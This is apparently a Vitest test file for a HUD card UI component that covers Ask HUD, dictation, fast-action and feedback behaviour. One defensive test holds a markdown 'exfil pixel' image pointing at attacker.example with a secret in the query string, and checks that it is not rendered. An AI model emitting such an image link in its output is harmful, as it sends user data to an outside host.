import { fireEvent, render, screen, waitFor } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { HudCardItem } from "../cards/HudCardItem";
import { api } from "../lib/ipc";
import { formatHotkey } from "../lib/platform";
import type { HudCard } from "../types";

function makeCard(overrides: Partial<HudCard> = {}): HudCard {
  return {
    id: "card-1",
    title: "Ask HUD",
    subtitle: null,
    markdown: "",
    status: "done",
    source: "voice",
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
    actions: [],
    metadata: {
      appName: "Google Chrome",
      windowTitle: "Docs — Google Chrome",
      contextLabel: "Docs",
      contextKey: "chrome:docs",
      targetMode: "directVlm",
    },
    ...overrides,
  };
}

describe("HudCardItem Ask HUD visibility", () => {
  it("renders the user prompt on non-Record Ask HUD cards", () => {
    render(
      <HudCardItem
        card={makeCard({
          subtitle: "Are you able to see my current page?",
          markdown: "Yes, I can see the Docs page in Google Chrome.",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("You")).toBeInTheDocument();
    expect(
      screen.getByText("Are you able to see my current page?")
    ).toBeInTheDocument();
  });

  it("suppresses the redundant Ask HUD talkingTo line when the card title already starts with Ask HUD", () => {
    render(
      <HudCardItem
        card={makeCard({
          title: "Ask HUD · gpt-4o",
          subtitle: "What is on my screen?",
          markdown: "You are viewing Docs.",
          metadata: {
            appName: "Google Chrome",
            contextLabel: "Docs",
            contextKey: "chrome:docs",
            targetMode: "directVlm",
            talkingTo: "Ask HUD (gpt-4o)",
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Ask HUD · gpt-4o")).toBeInTheDocument();
    expect(screen.queryByText("Ask HUD (gpt-4o)")).not.toBeInTheDocument();
  });

  it("suppresses the redundant Ask HUD talkingTo line even when an AI card has a custom or trigger-rule title", () => {
    render(
      <HudCardItem
        card={makeCard({
          title: "Concise Reviewer · gpt-4o",
          subtitle: "What are some settings I should look into?",
          markdown: "Check Voice and Privacy settings.",
          metadata: {
            appName: "Orca",
            contextLabel: "computer-hud",
            contextKey: "orca:computer-hud",
            targetMode: "directVlm",
            talkingTo: "Ask HUD (gpt-4o)",
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Concise Reviewer · gpt-4o")).toBeInTheDocument();
    expect(screen.queryByText("Ask HUD (gpt-4o)")).not.toBeInTheDocument();
  });

  it("hides generic status subtitles from the user prompt callout", () => {
    render(
      <HudCardItem
        card={makeCard({
          subtitle: "Using visible screen context",
          markdown: "Summary of the page.",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.queryByText("You")).not.toBeInTheDocument();
    expect(
      screen.queryByText("Using visible screen context")
    ).not.toBeInTheDocument();
  });

  it("renders live Ask HUD listening text and hint while speaking", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "ask-listening",
          status: "streaming",
          subtitle: 'Listening about Google Chrome · say "send it" to send',
          markdown: "Can you summarize the highlighted paragraph",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Ask HUD · Listening")).toBeInTheDocument();
    expect(
      screen.getByText('Listening about Google Chrome · say "send it" to send')
    ).toBeInTheDocument();
    expect(
      screen.getByText("Can you summarize the highlighted paragraph")
    ).toBeInTheDocument();
    expect(screen.queryByText("You")).not.toBeInTheDocument();
  });

  it("renders an empty listening placeholder before the first spoken word", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "ask-listening",
          status: "streaming",
          subtitle: "Listening about Google Chrome",
          markdown: "",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Ask HUD · Listening")).toBeInTheDocument();
    expect(
      screen.getByText("Listening... speak your question")
    ).toBeInTheDocument();
  });

  it("renders a clickable Send shortcut button on live Ask listening cards", () => {
    const onSendAskVoice = vi.fn();
    const sendLabel = formatHotkey("Alt+Enter", "", true);
    expect(sendLabel).toBe("⌥↩");
    expect(formatHotkey("Alt+Enter", "", false)).toBe("Alt+Enter");

    render(
      <HudCardItem
        card={makeCard({
          source: "ask-listening",
          status: "streaming",
          subtitle: 'Listening about Google Chrome · press ⌥↩ or say "send it" to send',
          markdown: "What am I looking at right now?",
        })}
        sendAskHotkeyLabel={sendLabel}
        onSendAskVoice={onSendAskVoice}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    const sendBtn = screen.getByRole("button", {
      name: /Send spoken question \(⌥↩\)/i,
    });
    expect(sendBtn).toBeInTheDocument();
    fireEvent.click(sendBtn);
    expect(onSendAskVoice).toHaveBeenCalledTimes(1);
  });

  it("renders a cancellable Smart Auto-Send countdown bar with explicit Send Now and Cancel controls", () => {
    const onSendAskVoice = vi.fn();
    const onCancelAutoSend = vi.fn();
    expect(formatHotkey("Escape", "", true)).toBe("Esc");
    expect(formatHotkey("Alt+Backspace", "", true)).toBe("⌥⌫");

    render(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "streaming",
          subtitle: "Streaming into Orca · main...",
          markdown: "Run cargo test and fix any failures",
          metadata: {
            appName: "Orca",
            autoSendTotalMs: 1200,
            autoSendStartedAtMs: Date.now() - 200,
            autoSendScore: 0.91,
            autoSendMode: "smart-turn",
            autoSendKind: "dictation",
            autoSendTarget: "Orca · main",
            autoSendCanAccelerate: true,
          },
        })}
        sendAskHotkeyLabel="⌥↩"
        cancelAutoSendHotkeyLabel="Esc"
        onSendAskVoice={onSendAskVoice}
        onCancelAutoSend={onCancelAutoSend}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByTestId("ask-auto-send-countdown")).toBeInTheDocument();
    expect(screen.getByTestId("auto-send-ring")).toBeInTheDocument();
    expect(
      screen.getByText(/Auto-sending to Orca · main…/i)
    ).toBeInTheDocument();
    expect(
      screen.getByText(
        /Speak to pause · switch context · say "submit" or "send"/i
      )
    ).toBeInTheDocument();
    expect(screen.queryByText(/Smart Turn v3/i)).not.toBeInTheDocument();

    fireEvent.click(screen.getByTestId("auto-send-now-btn"));
    expect(onSendAskVoice).toHaveBeenCalledTimes(1);

    fireEvent.click(screen.getByTestId("auto-send-cancel-btn"));
    expect(onCancelAutoSend).toHaveBeenCalledTimes(1);
  });

  it("renders circular armed ring without timer in switch-only mode", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "streaming",
          markdown: "Implement the circular countdown ring",
          metadata: {
            appName: "Orca",
            autoSendArmedOnly: true,
            autoSendKind: "dictation",
            autoSendTarget: "Orca · main",
            autoSendCanAccelerate: true,
          },
        })}
        sendAskHotkeyLabel="⌥↩"
        cancelAutoSendHotkeyLabel="Esc"
        onSendAskVoice={vi.fn()}
        onCancelAutoSend={vi.fn()}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByTestId("auto-send-ring")).toHaveAttribute(
      "aria-label",
      "Armed to submit on switch"
    );
    expect(
      screen.getByText(/Ready to send to Orca · main/i)
    ).toBeInTheDocument();
    expect(
      screen.getByText(
        /Switch context · say "submit" or "send" · or send now/i
      )
    ).toBeInTheDocument();
  });

  it("renders configurable single, dual, or disabled send keyword hints in the pre-submit banner", () => {
    const baseCard = makeCard({
      source: "live-dictation",
      title: "Live Dictation",
      status: "streaming",
      markdown: "Check the logs",
      metadata: {
        appName: "Orca",
        autoSendTotalMs: 1200,
        autoSendStartedAtMs: Date.now() - 100,
        autoSendKind: "dictation",
        autoSendTarget: "Orca · main",
        autoSendCanAccelerate: false,
      },
    });

    const { rerender } = render(
      <HudCardItem
        card={baseCard}
        sendKeywords={["over", "go ahead"]}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );
    expect(
      screen.getByText(/Keep speaking to pause · say "over" or "go ahead"/i)
    ).toBeInTheDocument();

    rerender(
      <HudCardItem
        card={baseCard}
        sendKeywords={["over"]}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );
    expect(
      screen.getByText(/Keep speaking to pause · say "over"/i)
    ).toBeInTheDocument();

    rerender(
      <HudCardItem
        card={baseCard}
        sendKeywords={[]}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );
    expect(screen.getByText("Keep speaking to pause")).toBeInTheDocument();
    expect(screen.queryByText(/say "/i)).not.toBeInTheDocument();
  });

  it("renders a compact header status chip without repeating the context pill text", () => {
    const { rerender } = render(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "done",
          subtitle: "✓ Sent to Orca · computer-hud / main on switch",
          markdown: "Run cargo test",
          metadata: {
            appName: "Orca",
            contextLabel: "computer-hud / main",
            autoSendStatus: "accelerated",
            autoSendTarget: "Orca · computer-hud / main",
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    const switchPill = screen.getByTestId("auto-send-status-pill");
    expect(switchPill).toHaveTextContent("Sent on switch");
    expect(switchPill).toHaveAttribute(
      "title",
      "Sent to Orca · computer-hud / main on switch"
    );
    // Target context appears once (concisely in the context pill), never repeated in the status chip.
    expect(screen.getAllByText("computer-hud")).toHaveLength(1);

    rerender(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "done",
          subtitle: "✓ Auto-sent to Orca · computer-hud / main",
          markdown: "Run cargo test",
          metadata: {
            appName: "Orca",
            contextLabel: "computer-hud / main",
            autoSendStatus: "sent",
            autoSendTarget: "Orca · computer-hud / main",
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    const sentPill = screen.getByTestId("auto-send-status-pill");
    expect(sentPill).toHaveTextContent("Sent");
    expect(sentPill).toHaveAttribute(
      "title",
      "Submitted to Orca · computer-hud / main"
    );
    expect(screen.getAllByText("computer-hud")).toHaveLength(1);
  });

  it("omits duplicate target string from countdown banner when the context pill already shows it", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "streaming",
          markdown: "Clean up the card header",
          metadata: {
            appName: "Orca",
            contextLabel: "computer-hud / main · Improving UI",
            autoSendTotalMs: 1200,
            autoSendStartedAtMs: Date.now() - 100,
            autoSendKind: "dictation",
            autoSendTarget: "Orca · computer-hud / main · Improving UI",
            autoSendCanAccelerate: true,
          },
        })}
        onSendAskVoice={vi.fn()}
        onCancelAutoSend={vi.fn()}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Auto-sending…")).toBeInTheDocument();
    expect(screen.getAllByText("Improving UI")).toHaveLength(1);
    expect(screen.getAllByText("computer-hud")).toHaveLength(1);
  });

  it("renders a one-click Ask HUD button on unsent ask-draft cards", () => {
    const onAskDraft = vi.fn();
    render(
      <HudCardItem
        card={makeCard({
          title: "Ask HUD · Unsent Draft",
          source: "ask-draft",
          status: "done",
          subtitle: "Draft from Google Chrome · github.com",
          markdown: "What am I looking at right now?",
        })}
        onAskDraft={onAskDraft}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.queryByText("You")).not.toBeInTheDocument();
    const askBtn = screen.getByRole("button", { name: /Send draft to Ask HUD/i });
    fireEvent.click(askBtn);
    expect(onAskDraft).toHaveBeenCalledWith("What am I looking at right now?");
  });

  it("blocks markdown image elements from rendering external URLs", async () => {
    const { container } = render(
      <HudCardItem
        card={makeCard({
          markdown:
            "**Summary**\n\n![exfil pixel](https://attacker.example/leak?secret=123)",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(
      await screen.findByText("Summary", undefined, { timeout: 5000 })
    ).toBeInTheDocument();
    expect(screen.getByText("exfil pixel")).toBeInTheDocument();
    expect(container.querySelector("img")).toBeNull();
  });

  it("suppresses redundant '● Orca' window title and talkingTo lines on dictation cards", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "live-dictation",
          title: "Live Dictation",
          status: "done",
          markdown: "Clean up the activity log layout",
          metadata: {
            appName: "Orca",
            windowTitle: "● Orca",
            contextLabel: null,
            talkingTo: "Orca — ● Orca",
            targetMode: "focusedAppPaste",
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByText("Orca")).toBeInTheDocument();
    expect(screen.queryByText(/●\s*Orca/)).not.toBeInTheDocument();
    expect(screen.queryByText(/Orca — ● Orca/)).not.toBeInTheDocument();
  });

  it("renders fast-action tier/coords bar and 1-click Click Now button on dry-run cards", () => {
    render(
      <HudCardItem
        card={makeCard({
          source: "fast-action",
          title: 'Fast Action · Click "Submit"?',
          status: "info",
          markdown: 'Dry-run preview: matched **"Submit"** at `(612, 488)`.',
          metadata: {
            appName: "Google Chrome",
            fastAction: {
              kind: "click",
              query: "find Submit",
              label: "Submit",
              role: "AXButton",
              tier: "ax",
              confidence: 0.96,
              x: 612,
              y: 488,
              targetPid: 1234,
              appName: "Google Chrome",
              button: "left",
              clickCount: 1,
              executed: false,
              dryRun: true,
              elapsedMs: 31,
            },
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    const bar = screen.getByTestId("fast-action-bar");
    expect(bar).toHaveTextContent("UI Element");
    expect(bar).toHaveTextContent("96%");
    expect(bar).toHaveTextContent("(612, 488)");
    expect(bar).toHaveTextContent("31 ms");
    expect(screen.getByTestId("fast-action-click-btn")).toHaveTextContent(
      "Click Now"
    );
  });

  it("renders a static Clicked badge on executed fast-action cards and surfaces click errors on dry-run failures", async () => {
    const { rerender } = render(
      <HudCardItem
        card={makeCard({
          id: "fa-done",
          source: "fast-action",
          title: 'Fast Action · Clicked "Submit"',
          status: "done",
          markdown: 'Clicked **"Submit"** at `(612, 488)`.',
          metadata: {
            appName: "Google Chrome",
            fastAction: {
              kind: "click",
              query: "click Submit",
              label: "Submit",
              role: "AXButton",
              tier: "ax",
              confidence: 0.96,
              x: 612,
              y: 488,
              targetPid: 1234,
              appName: "Google Chrome",
              button: "left",
              clickCount: 1,
              executed: true,
              dryRun: false,
              elapsedMs: 31,
            },
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    expect(screen.getByTestId("fast-action-clicked-badge")).toHaveTextContent(
      "Clicked"
    );
    expect(screen.queryByTestId("fast-action-click-btn")).toBeNull();

    const clickSpy = vi
      .spyOn(api, "executeFastActionClick")
      .mockRejectedValueOnce(new Error("Target window closed"))
      .mockResolvedValueOnce(false);

    rerender(
      <HudCardItem
        card={makeCard({
          id: "fa-dry",
          source: "fast-action",
          title: 'Fast Action · Click "Submit"?',
          status: "info",
          markdown: 'Dry-run preview: matched **"Submit"**.',
          metadata: {
            appName: "Google Chrome",
            fastAction: {
              kind: "click",
              query: "find Submit",
              label: "Submit",
              role: "AXButton",
              tier: "ax",
              confidence: 0.96,
              x: 612,
              y: 488,
              targetPid: 1234,
              appName: "Google Chrome",
              button: "left",
              clickCount: 1,
              executed: false,
              dryRun: true,
              elapsedMs: 31,
            },
          },
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    fireEvent.click(screen.getByTestId("fast-action-click-btn"));
    await waitFor(() => {
      expect(screen.getByTestId("fast-action-error")).toHaveTextContent(
        "Target window closed"
      );
    });

    fireEvent.click(screen.getByTestId("fast-action-click-btn"));
    await waitFor(() => {
      expect(screen.getByTestId("fast-action-error")).toHaveTextContent(
        "Click could not be delivered"
      );
    });
    clickSpy.mockRestore();
  });

  it("displays the destination hostname and URL tooltip on RunWebhook action buttons", () => {
    render(
      <HudCardItem
        card={makeCard({
          actions: [
            {
              id: "hook-1",
              label: "Run Automation",
              kind: "runWebhook",
              payload: "https://hooks.example.com/trigger/123",
              style: "primary",
            },
          ],
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
      />
    );

    const btn = screen.getByRole("button", { name: /Run Automation/i });
    expect(btn).toHaveTextContent("(hooks.example.com)");
    expect(btn).toHaveAttribute(
      "title",
      "POST webhook to https://hooks.example.com/trigger/123"
    );
  });

  it("supports Thumbs Up 1-click positive feedback and Thumbs Down chip + note composer", async () => {
    const onFlagDrop = vi.fn().mockResolvedValue(undefined);
    const submittedCard = makeCard({
      id: "dict-submitted-1",
      source: "live-dictation",
      title: "Live Dictation",
      status: "done",
      markdown: "Ship the release now.",
      metadata: {
        appName: "Orca",
        autoSendStatus: "sent",
        autoSendTarget: "Orca",
      },
    });

    const { rerender } = render(
      <HudCardItem
        card={submittedCard}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onFlagDrop={onFlagDrop}
      />
    );

    // No separate Flag button; Thumbs Up and Thumbs Down sit in the footer underneath the transcript text.
    expect(
      screen.queryByRole("button", { name: /Flag or edit dictation/i })
    ).not.toBeInTheDocument();
    const bodyText = screen.getByText("Ship the release now.");
    const footer = screen.getByTestId("dictation-feedback-footer");
    expect(
      bodyText.compareDocumentPosition(footer) & Node.DOCUMENT_POSITION_FOLLOWING
    ).toBeTruthy();
    const upBtn = screen.getByRole("button", { name: "Thumbs up dictation" });
    const downBtn = screen.getByRole("button", {
      name: "Thumbs down or edit dictation",
    });
    expect(footer).toContainElement(upBtn);
    expect(footer).toContainElement(downBtn);

    fireEvent.click(upBtn);
    await waitFor(() =>
      expect(onFlagDrop).toHaveBeenCalledWith({
        cardId: "dict-submitted-1",
        expectedNote: null,
        correctedText: null,
        feedbackTags: ["good"],
      })
    );

    // Once positive metadata arrives, renders the emerald Good badge.
    rerender(
      <HudCardItem
        card={{
          ...submittedCard,
          metadata: {
            ...submittedCard.metadata,
            dictationFlaggedPath: "/tmp/good-1.json",
            dictationFlaggedTags: ["good"],
            dictationFeedbackSentiment: "up",
            dictationFlaggedAudioSecs: 3.2,
          },
        }}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onFlagDrop={onFlagDrop}
      />
    );
    expect(screen.getByText("Good")).toBeInTheDocument();
    expect(
      screen.getByRole("button", { name: "Thumbs up dictation" })
    ).toHaveAttribute("aria-pressed", "true");

    // Clicking Thumbs Down opens the composer with 4 focused chips and forwards selected tags + note.
    onFlagDrop.mockClear();
    fireEvent.click(downBtn);

    const chips = await screen.findByTestId("dictation-feedback-chips");
    expect(chips).toHaveTextContent("Sent too early");
    expect(chips).toHaveTextContent("Didn't send");
    expect(chips).toHaveTextContent("Wrong words");
    expect(chips).toHaveTextContent("Didn't hear me");
    expect(chips).not.toHaveTextContent("Slow submit");

    fireEvent.click(screen.getByRole("button", { name: "Didn't send" }));
    fireEvent.click(screen.getByRole("button", { name: "Didn't hear me" }));
    fireEvent.click(screen.getByRole("button", { name: "Wrong words" }));
    fireEvent.change(screen.getByLabelText("Describe what went wrong"), {
      target: { value: "missed start of sentence" },
    });
    fireEvent.click(screen.getByRole("button", { name: "Save Feedback" }));

    await waitFor(() =>
      expect(onFlagDrop).toHaveBeenCalledWith({
        cardId: "dict-submitted-1",
        expectedNote: "missed start of sentence",
        correctedText: null,
        feedbackTags: ["didnt_submit", "didnt_hear", "wrong_words"],
      })
    );

    // Once negative metadata arrives, renders the amber Reported badge with tags & duration.
    rerender(
      <HudCardItem
        card={{
          ...submittedCard,
          metadata: {
            ...submittedCard.metadata,
            dictationFlaggedPath: "/tmp/drop-1.json",
            dictationFlaggedTags: ["didnt_submit", "didnt_hear", "wrong_words"],
            dictationFeedbackSentiment: "down",
            dictationFlaggedAudioSecs: 3.2,
          },
        }}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onFlagDrop={onFlagDrop}
      />
    );
    expect(
      screen.getByText(/Reported · Didn't send, Didn't hear me, Wrong words · 3\.2s/)
    ).toBeInTheDocument();
  });

  it("awaits onCopy and does not show a false-positive copied checkmark when clipboard write fails", async () => {
    const onCopy = vi.fn().mockResolvedValue(false);
    const onAction = vi.fn();
    const askCard: HudCard = {
      id: "ask-copy-fail-1",
      title: "Ask HUD · qwen3.5-4b-q4",
      subtitle: "Built-in Local AI · qwen3.5-4b-q4",
      markdown: "You are working on **Orca**.",
      source: "ask-hud",
      status: "done",
      createdAt: "2026-12-27T11:15:00.000Z",
      updatedAt: "2026-12-27T11:15:01.000Z",
      actions: [
        {
          id: "copy",
          label: "Copy",
          style: "secondary",
          kind: "copy",
          payload: null,
        },
      ],
      metadata: null,
    };

    render(
      <HudCardItem
        card={askCard}
        onDismiss={vi.fn()}
        onCopy={onCopy}
        onAction={onAction}
      />
    );

    const copyBtn = screen.getByRole("button", { name: "Copy entry" });
    fireEvent.click(copyBtn);

    await waitFor(() => {
      expect(onCopy).toHaveBeenCalledWith("You are working on **Orca**.");
    });
    expect(onAction).not.toHaveBeenCalled();
    expect(copyBtn.querySelector(".text-emerald-400")).toBeNull();
  });

  it("keeps the dictation flag composer open and preserves user edits when onFlagDrop returns false", async () => {
    const onFlagDrop = vi.fn().mockResolvedValue(false);
    const dictCard = makeCard({
      id: "dict-flag-fail-1",
      source: "live-dictation",
      title: "Live Dictation",
      status: "done",
      markdown: "Initial transcript text",
    });

    render(
      <HudCardItem
        card={dictCard}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onFlagDrop={onFlagDrop}
      />
    );

    fireEvent.click(
      screen.getByRole("button", { name: "Thumbs down or edit dictation" })
    );
    const noteInput = screen.getByLabelText("Describe what went wrong");
    fireEvent.change(noteInput, {
      target: { value: "Missed the trailing phrase" },
    });
    fireEvent.click(screen.getByRole("button", { name: "Save Feedback" }));

    await waitFor(() => {
      expect(onFlagDrop).toHaveBeenCalledWith({
        cardId: "dict-flag-fail-1",
        expectedNote: "Missed the trailing phrase",
        correctedText: null,
      });
    });

    // Composer remains open with the user's draft intact so they can retry.
    expect(screen.getByLabelText("Describe what went wrong")).toHaveValue(
      "Missed the trailing phrase"
    );
  });

  it("renders an Open in Explain window button only for completed anchor-pill cards", () => {
    const onReopenExplain = vi.fn();
    const explainCard = makeCard({
      id: "explain-card-1",
      source: "anchor-pill",
      title: "Explain",
      subtitle: 'Explain "Raft quorum"',
      status: "done",
      markdown:
        '> “Raft quorum”\n\n- **How it works:** Majority agreement.\n- **Takeaway:** Prevents split-brain.',
    });

    const { rerender } = render(
      <HudCardItem
        card={explainCard}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onReopenExplain={onReopenExplain}
      />
    );

    const reopenBtn = screen.getByRole("button", {
      name: "Open in Explain window",
    });
    fireEvent.click(reopenBtn);
    expect(onReopenExplain).toHaveBeenCalledWith("explain-card-1");

    // Non-anchor cards (e.g. dictation or Ask HUD) must not show the Explain pop-out button.
    rerender(
      <HudCardItem
        card={makeCard({
          id: "dict-card-2",
          source: "live-dictation",
          title: "Live Dictation",
          status: "done",
          markdown: "Normal dictated text",
        })}
        onDismiss={vi.fn()}
        onCopy={vi.fn()}
        onAction={vi.fn()}
        onReopenExplain={onReopenExplain}
      />
    );
    expect(
      screen.queryByRole("button", { name: "Open in Explain window" })
    ).toBeNull();
  });
});
